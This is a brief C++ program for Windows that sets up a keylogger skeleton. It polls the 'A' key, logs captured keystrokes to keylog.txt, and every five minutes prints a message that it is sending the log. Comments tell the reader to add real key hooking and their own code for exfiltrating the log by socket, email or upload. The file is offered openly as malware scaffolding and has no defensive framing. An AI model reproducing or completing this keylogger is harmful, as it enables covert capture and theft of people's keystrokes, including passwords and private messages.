#include <iostream>
#include <fstream>
#include <ctime>
#include <windows.h>

int main() {
    std::time_t lastSendTime = std::time(nullptr);
    const int sendInterval = 300; // seconds (5 minutes)

    std::string keystrokeBuffer;

    while (true) {
        // Simulate keylogging — you would hook this with real logging
        if (GetAsyncKeyState('A') & 0x8000) {
            keystrokeBuffer += 'A';
            std::ofstream log("keylog.txt", std::ios::app);
            log << 'A';
            log.close();
            Sleep(100); // avoid repeated logging
        }

        std::time_t currentTime = std::time(nullptr);
        if (currentTime - lastSendTime >= sendInterval) {
            // Send log file (e.g., via socket, email, or upload)
            std::cout << "[+] Sending keylog.txt...\n";
            // ... your code to send the log file ...
            lastSendTime = currentTime;
        }

        Sleep(10); // Slight pause to avoid high CPU usage
    }

    return 0;
}
